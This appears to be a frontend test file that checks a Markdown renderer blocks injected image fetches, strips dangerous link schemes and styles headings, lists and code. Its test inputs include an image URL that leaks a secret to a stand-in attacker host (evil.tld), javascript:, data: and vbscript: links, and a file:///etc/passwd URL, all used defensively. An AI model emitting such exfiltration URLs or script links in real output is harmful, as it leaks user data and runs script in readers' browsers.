import { describe, it, expect } from "vitest";
import { render, screen } from "@testing-library/react";
import { Markdown, safeUrlTransform } from "./Markdown";

/** S4 (security hardening) — untrusted markdown must not fetch anything. */
describe("Markdown", () => {
  it("never renders an <img>, so an injected image URL is not fetched", () => {
    const { container } = render(
      <Markdown>{"Looks fine ![x](https://evil.tld/leak?q=SECRET) done"}</Markdown>,
    );
    expect(container.querySelector("img")).toBeNull();
    const placeholder = screen.getByTestId("md-image-placeholder");
    expect(placeholder.textContent).toContain("https://evil.tld/leak?q=SECRET");
  });

  it("opens links in a new tab without opener or referrer", () => {
    render(<Markdown>{"see [docs](https://example.com/docs)"}</Markdown>);
    const link = screen.getByRole("link", { name: "docs" });
    expect(link.getAttribute("href")).toBe("https://example.com/docs");
    expect(link.getAttribute("target")).toBe("_blank");
    expect(link.getAttribute("rel")).toBe("noopener noreferrer nofollow");
  });

  it("drops dangerous link schemes", () => {
    render(<Markdown>{"[a](javascript:alert(1)) [b](data:text/html,<b>x</b>) [c](vbscript:x)"}</Markdown>);
    const els = screen.queryAllByText(/^[abc]$/);
    expect(els).toHaveLength(3);
    for (const el of els) {
      expect(el.getAttribute("href")).toBeNull();
    }
  });
});

describe("safeUrlTransform", () => {
  it.each([
    ["https://example.com", "https://example.com"],
    ["http://example.com", "http://example.com"],
    ["mailto:a@b.c", "mailto:a@b.c"],
    ["/relative/path", "/relative/path"],
    ["#anchor", "#anchor"],
    ["javascript:alert(1)", ""],
    ["data:text/html,x", ""],
    ["file:///etc/passwd", ""],
  ])("%s → %s", (input, expected) => {
    expect(safeUrlTransform(input)).toBe(expected);
  });
});

const SKILL_BODY = [
  "# Flaky tests",
  "",
  "## Flag",
  "- Real time: `Date.now()` without fake timers.",
  "- Fixed waits.",
  "",
  "1. Cite the line.",
  "2. Name the fix.",
  "",
  "```ts",
  "vi.useFakeTimers();",
  "```",
].join("\n");

describe("Markdown variant=document", () => {
  it("gives headings their own size and weight", () => {
    render(<Markdown variant="document">{SKILL_BODY}</Markdown>);

    const title = screen.getByRole("heading", { level: 1, name: "Flaky tests" });
    const section = screen.getByRole("heading", { level: 2, name: "Flag" });

    expect(title.style.fontSize).toBe("20px");
    expect(title.style.fontWeight).toBe("700");
    expect(section.style.fontSize).toBe("15.5px");
  });

  it("keeps list markers that Tailwind's preflight removes", () => {
    const { container } = render(<Markdown variant="document">{SKILL_BODY}</Markdown>);

    const bulletList = container.querySelector("ul");
    const numberedList = container.querySelector("ol");

    expect(bulletList?.style.listStyleType).toBe("disc");
    expect(numberedList?.style.listStyleType).toBe("decimal");
    expect(container.querySelectorAll("li")).toHaveLength(4);
  });

  it("styles a code block as a block, and inline code as inline", () => {
    const { container } = render(<Markdown variant="document">{SKILL_BODY}</Markdown>);

    const blockCode = container.querySelector("pre code") as HTMLElement;
    const inlineCode = screen.getByText("Date.now()");

    expect(container.querySelector("pre")?.style.borderRadius).toBe("8px");
    expect(blockCode.style.background).toBe("");
    expect(inlineCode.style.background).toBe("var(--bg-hover)");
  });

  it("leaves the default inline variant unstyled for headings and lists", () => {
    const { container } = render(<Markdown>{SKILL_BODY}</Markdown>);

    const title = screen.getByRole("heading", { level: 1, name: "Flaky tests" });

    expect(title.style.fontSize).toBe("");
    expect(container.querySelector("ul")?.style.listStyleType).toBe("");
  });
});
